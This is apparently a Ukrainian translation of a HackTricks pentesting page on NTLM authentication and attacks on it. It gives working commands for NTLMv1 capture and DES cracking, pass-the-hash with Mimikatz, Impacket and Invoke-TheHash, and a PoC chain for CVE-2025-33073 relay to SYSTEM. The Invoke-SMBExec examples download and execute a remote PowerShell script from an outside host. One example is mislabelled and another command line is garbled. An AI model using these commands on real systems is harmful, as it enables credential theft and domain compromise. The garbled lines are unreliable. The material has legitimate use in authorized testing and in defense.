# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

У середовищах, де використовуються **Windows XP і Server 2003** , застосовуються хеші LM (Lan Manager), хоча загальновідомо, що їх можна легко скомпрометувати. Окремий хеш LM — `AAD3B435B51404EEAAD3B435B51404EE` — вказує на те, що LM не використовується, і є хешем порожнього рядка.

За замовчуванням основним методом є протокол автентифікації **Kerberos** . NTLM (NT LAN Manager) використовується за певних обставин: якщо Active Directory відсутня, домен не існує, Kerberos не працює через неправильне налаштування або якщо підключення здійснюються за IP-адресою, а не за дійсним іменем хоста.

Наявність заголовка **"NTLMSSP"** у мережевих пакетах свідчить про процес автентифікації NTLM.

Підтримку протоколів автентифікації LM, NTLMv1 і NTLMv2 забезпечує спеціальна DLL-бібліотека, розташована за адресою `%windir%\Windows\System32\msv1\_0.dll`.

**Ключові моменти**:

- Хеші LM вразливі, а порожній хеш LM (`AAD3B435B51404EEAAD3B435B51404EE`) свідчить про те, що LM не використовується.
- Kerberos — метод автентифікації за замовчуванням, а NTLM використовується лише за певних умов.
- Пакети автентифікації NTLM можна розпізнати за заголовком "NTLMSSP".
- Протоколи LM, NTLMv1 і NTLMv2 підтримуються системним файлом `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 і NTLMv2

Перевірити й налаштувати протокол, який використовуватиметься, можна так:

### <span class="translation-source-anchor" id="gui"></span>Графічний інтерфейс

Запустіть _secpol.msc_ -> Локальні політики -> Параметри безпеки -> Мережева безпека: рівень автентифікації LAN Manager. Є 6 рівнів (від 0 до 5).

![LM, NTLMv1 і NTLMv2 — графічний інтерфейс: запустіть secpol.msc — Локальні політики — Параметри безпеки — Мережева безпека: рівень автентифікації LAN Manager. Є 6 рівнів (від 0 до 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Реєстр

Так буде встановлено рівень 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Можливі значення:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Базова схема автентифікації домену NTLM

1. Користувач **вводить свої** **облікові дані**
2. Клієнтський комп’ютер **надсилає запит на автентифікацію** , передаючи **ім’я домену** та **ім’я користувача**
3. **Сервер** надсилає **виклик**
4. **Клієнт шифрує** **виклик** ключем, яким є хеш пароля, і надсилає його як відповідь
5. **Сервер надсилає** **контролеру домену** **ім’я домену, ім’я користувача, виклик і відповідь**. Якщо Active Directory **не налаштовано** або ім’я домену збігається з ім’ям сервера, облікові дані **перевіряються локально**.
6. **Контролер домену перевіряє, чи все правильно** , і надсилає інформацію серверу

**Сервер** і **контролер домену** можуть створити **захищений канал** через сервер **Netlogon** , оскільки контролеру домену відомий пароль сервера (він міститься в базі даних **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Схема локальної автентифікації NTLM

Автентифікація відбувається так само, як згадано **вище, але** **сервер** знає **хеш користувача** , який намагається автентифікуватися, оскільки він зберігається у файлі **SAM** . Отже, замість звернення до контролера домену **сервер сам перевіряє** , чи може користувач пройти автентифікацію.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Виклик NTLMv1

**Довжина виклику становить 8 байтів** , а **відповідь має довжину 24 байти** .

**NT-хеш (16 байтів)** розбивається на **3 частини по 7 байтів** (7B + 7B + (2B+0x00\*5)): **остання частина доповнюється нулями**. Потім **виклик** **шифрується окремо** кожною частиною, а **отримані** зашифровані байти **об’єднуються**. Разом: 8B + 8B + 8B = 24Bytes.

**Проблеми**:

- Брак **випадковості**
- На 3 частини можна **нападати окремо** , щоб знайти NT-хеш
- **DES можна зламати**
- Третій ключ завжди складається з **5 нулів**.
- Для **того самого виклику** **відповідь** буде **однаковою**. Тож ви можете надіслати жертві як **виклик** рядок «**1122334455667788**», а потім атакувати відповідь за допомогою **попередньо обчислених райдужних таблиць**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Атака на NTLMv1

Делегування без обмежень рідше трапляється в сучасних середовищах, але доступною **службою диспетчера друку** все ще можуть скористатися, щоб змусити такий вузол пройти автентифікацію.

Можна скористатися обліковими даними або сеансами, які вже маєте в AD, щоб **попросити принтер пройти автентифікацію** на **вузлі під вашим контролем**. Потім за допомогою `metasploit auxiliary/server/capture/smb` або `responder` можна **встановити виклик автентифікації 1122334455667788**, перехопити спробу автентифікації і, якщо для неї використовувався **NTLMv1** , **зламати його**.\
Якщо ви використовуєте `responder`, можна спробувати **використати прапорець `--lm`** , щоб спробувати **понизити рівень** **автентифікації**.\
_Зверніть увагу: для цієї техніки автентифікація має виконуватися з використанням NTLMv1 (NTLMv2 не підходить)._

Пам’ятайте, що під час автентифікації принтер використовуватиме обліковий запис комп’ютера, а облікові записи комп’ютерів мають **довгі випадкові паролі** , які ви **ймовірно, не зможете зламати** за допомогою поширених **словників**. Але під час автентифікації **NTLMv1** **використовується DES** ([докладніше тут](#ntlmv1-challenge)), тож за допомогою спеціалізованих сервісів для зламування DES вам вдасться зламати його (наприклад, можна скористатися [https://crack.sh/](https://crack.sh) або [https://ntlmv1.com/](https://ntlmv1.com)).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Атака на NTLMv1 за допомогою hashcat

NTLMv1 також можна атакувати за допомогою [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), який перетворює перехоплені повідомлення NTLMv1 у формати, придатні для Hashcat.<sup>[[1]](#references)</sup>

Команда

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

виведе наведене нижче:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Створіть файл із таким вмістом:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Запустіть hashcat (краще розподілити обчислення за допомогою такого інструмента, як hashtopolis), інакше це займе кілька днів.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

У цьому випадку ми знаємо, що пароль — password, тож для демонстрації трохи схитруємо:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Тепер потрібно скористатися hashcat-utilities, щоб перетворити зламані ключі DES на частини хешу NTLM:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Нарешті, остання частина:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Об’єднайте їх:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Виклик NTLMv2

**Довжина виклику становить 8 байтів** , і надсилаються **2 відповіді**: одна має довжину **24 байти** , а довжина **іншої** є **змінною**.

**Перша відповідь** формується шифруванням за допомогою **HMAC_MD5** **рядка** , що складається з **клієнта й домену** , використовуючи як **ключ** **хеш MD4** від **NT-хешу**. Потім **результат** використовуватиметься як **ключ** для шифрування **виклику** за допомогою **HMAC_MD5** . До нього **додається 8-байтовий виклик клієнта**. Разом: 24 Б.

**Друга відповідь** формується з використанням **кількох значень** (нового виклику клієнта, **мітки часу** для запобігання **атакам повторного відтворення** тощо).

Якщо у вас є **PCAP-файл з успішним обміном даними автентифікації**, витягніть домен, ім’я користувача, виклик сервера та відповідь NTLMv2, підготуйте дамп у форматі Hashcat і скористайтеся режимом `5600`, щоб спробувати відновити пароль. В архівному практичному посібнику збережено процедуру вилучення полів пакета, а приклади Hashcat описують актуальний підтримуваний формат.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Передавання хешу

**Отримавши хеш жертви**, ви можете використати його, щоб **видати себе за неї** .\
Вам потрібен **інструмент** , який **виконає** **автентифікацію NTLM за допомогою** цього **хешу**, **або** ви можете створити новий **сеансовий вхід** і **впровадити** цей **хеш** у **LSASS**, щоб під час будь-якої **автентифікації NTLM** використовувався цей **хеш.** Саме так працює mimikatz.

**Пам’ятайте: атаки Pass-the-Hash можна виконувати також за допомогою облікових записів комп’ютерів.**

### **Mimikatz**

**Потрібно запускати від імені адміністратора**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Це запускає процес від імені поточного локального користувача, тоді як LSASS пов’язує надані облікові дані з його вихідним мережевим входом. Після цього ви можете отримати доступ до мережевих ресурсів від імені вказаного користувача, так само як за допомогою `runas /netonly`, не знаючи пароль у відкритому вигляді.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash із Linux

За допомогою Pass-the-Hash із Linux можна виконувати код на комп’ютерах з Windows.\
[**Перегляньте практичні приклади виконання Pass-the-Hash за допомогою Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Скомпільовані інструменти Impacket для Windows

Завантажити[ бінарні файли Impacket для Windows можна тут](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (У цьому випадку потрібно вказати команду; cmd.exe і powershell.exe не підходять для отримання інтерактивної оболонки)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Є ще кілька бінарних файлів Impacket...

### Invoke-TheHash

Скрипти PowerShell можна отримати тут: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Ця функція поєднує попередні режими. Можна вказати **кілька хостів**, виключити окремі цілі та вибрати _SMBExec, WMIExec, SMBClient,_ або _SMBEnum_. Якщо вибрати **SMBExec** або **WMIExec** без параметра _**Command**_ , виконується лише перевірка наявності достатніх дозволів.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM: передавання хешу](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Редактор облікових даних Windows (WCE)

**Потрібно запускати від імені адміністратора**

Цей інструмент робить те саме, що й mimikatz (змінює пам’ять LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Ручне віддалене виконання команд у Windows за допомогою імені користувача та пароля


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Отримання облікових даних із хоста Windows

Докладніше див. у статті [**Викрадення облікових даних Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Атака Internal Monologue

Атака Internal Monologue — це прихована методика отримання облікових даних, яка дає змогу зловмиснику отримати хеші NTLM із комп’ютера жертви **без безпосередньої взаємодії з процесом LSASS**. На відміну від Mimikatz, який зчитує хеші безпосередньо з пам’яті й часто блокується рішеннями безпеки кінцевих пристроїв або Credential Guard, ця атака використовує **локальні виклики пакета автентифікації NTLM (MSV1_0) через інтерфейс постачальника підтримки безпеки (SSPI)**. Спочатку зловмисник **знижує рівень параметрів NTLM** (наприклад, LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic), щоб дозволити використання NetNTLMv1. Потім він видає себе за наявні токени користувачів, отримані від запущених процесів, і локально запускає автентифікацію NTLM, щоб згенерувати відповіді NetNTLMv1, використовуючи відомий виклик.<sup>[[4]](#references)</sup>

Отримавши ці відповіді NetNTLMv1, зловмисник може швидко відновити вихідні хеші NTLM за допомогою **попередньо обчислених райдужних таблиць**, що дає змогу здійснювати подальші атаки з передаванням хешу для латерального переміщення. Важливо, що атака Internal Monologue залишається прихованою, оскільки не створює мережевого трафіку, не впроваджує код і не ініціює прямого дампа пам’яті, тож захисникам важче її виявити, ніж традиційні методи на кшталт Mimikatz.

Якщо NetNTLMv1 не приймається через примусово застосовані політики безпеки, зловмисник може не отримати відповідь NetNTLMv1.

Щоб розв’язати цю проблему, інструмент Internal Monologue оновили: тепер він динамічно отримує серверний токен за допомогою `AcceptSecurityContext()`, щоб і надалі **перехоплювати відповіді NetNTLMv2** , якщо NetNTLMv1 не спрацьовує. Хоча NetNTLMv2 набагато важче зламати, він усе одно відкриває шлях до атак із ретрансляцією або офлайн-перебору в обмежених випадках.

Код PoC можна знайти тут: **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>Ретрансляція NTLM і Responder

**Докладніший посібник із виконання цих атак можна знайти тут:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Розбір викликів NTLM із мережевого перехоплення

**Можна скористатися** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>Відбиття *відбиття* NTLM і Kerberos через серіалізовані SPN (CVE-2025-33073)

У Windows є кілька засобів пом’якшення, покликаних запобігти атакам *відбиття* , коли автентифікацію NTLM (або Kerberos), що надходить із хоста, ретранслюють назад на **той самий** хост, щоб отримати привілеї SYSTEM.  

Microsoft зламала більшість публічних ланцюжків за допомогою MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) та пізніших виправлень, однак **CVE-2025-33073** показує, що захист усе ще можна обійти, використовуючи те, як **SMB-клієнт скорочує імена учасників-служб (SPN)** , що містять *маршалізовані* (серіалізовані) дані target-info.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Коротко про вразливість
1. Зловмисник реєструє **DNS-запис типу A** , мітка якого кодує маршалізований SPN, наприклад
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Жертву змушують пройти автентифікацію для цього імені хоста (PetitPotam, DFSCoerce тощо).
3. Коли SMB-клієнт передає цільовий рядок `cifs/srv11UWhRCAAAAA…` до `lsasrv!LsapCheckMarshalledTargetInfo`, виклик `CredUnmarshalTargetInfo` **видаляє** серіалізований блок даних, залишаючи **`cifs/srv1`**.
4. Тепер `msv1_0!SspIsTargetLocalhost` (або еквівалент Kerberos) вважає ціль *локальним хостом* , оскільки коротка частина імені хоста збігається з іменем комп’ютера (`SRV1`).
5. У результаті сервер встановлює `NTLMSSP_NEGOTIATE_LOCAL_CALL` і додає до контексту **маркер доступу SYSTEM процесу LSASS** (для Kerberos створюється ключ підсеансу з позначкою SYSTEM).
6. Ретрансляція цієї автентифікації за допомогою `ntlmrelayx.py` **або** `krbrelayx.py` надає повні права SYSTEM на тому самому хості.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>Швидкий PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Виправлення та заходи з пом’якшення наслідків
* Виправлення KB для **CVE-2025-33073** додає перевірку в `mrxsmb.sys::SmbCeCreateSrvCall`, яка блокує будь-яке SMB-з’єднання, ціль якого містить маршалізовані дані (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Увімкніть **підписування SMB** для цілей ретрансляції SMB. Для інших цілей оцініть вимоги до підписування або розширеного захисту відповідного протоколу, а також рівень установлених виправлень; саме підписування SMB не визначає, чи можлива ретрансляція HTTPS WinRM.
* Відстежуйте DNS-записи, схожі на `*<base64>...*`, і блокуйте вектори примусової автентифікації (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Ідеї для виявлення
* Мережеві перехоплення з `NTLMSSP_NEGOTIATE_LOCAL_CALL`, де IP-адреса клієнта ≠ IP-адресі сервера.
* Запит Kerberos AP-REQ, що містить ключ підсеансу, і ім’я принципала клієнта, яке збігається з іменем хоста.
* Входи SYSTEM у журнали Windows, події 4624/4648, за якими одразу відбувається віддалений запис через SMB із того самого хоста.<sup>[[5]](#references)</sup>

Серіалізоване DNS-ім’я з даними про ціль також може спрямувати примусову автентифікацію до зловмисника для **міжпротокольної ретрансляції** на кінцеву точку вебреєстрації AD CS. Це окремий сценарій, відмінний від відбиття на тому самому хості: [умови реєстрації ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), права на запис DNS, шлях примусової автентифікації та рівень виправлень цільового вузла потрібно оцінювати незалежно.

Відомості про варіант локального відбиття за **березень 2026 року** , який використовує **довільні порти SMB** та **повторне використання TCP-з’єднання** для отримання доступу як `NT AUTHORITY\SYSTEM`, див. тут:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Джерела
- [1] [evilmog/ntlmv1-multi – набір інструментів NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Приклади хешів Hashcat – NetNTLMv2 (режим 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – утиліти PowerShell для Pass the Hash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Атака Internal Monologue: отримання хешів NTLM без звернення до LSASS](https://github.com/eladshamir/Internal-Monologue)
- [5] [Відбиття NTLM померло, хай живе відбиття NTLM!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Злам хешу NTLMv2 – 801Labs (Інтернет-архів)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
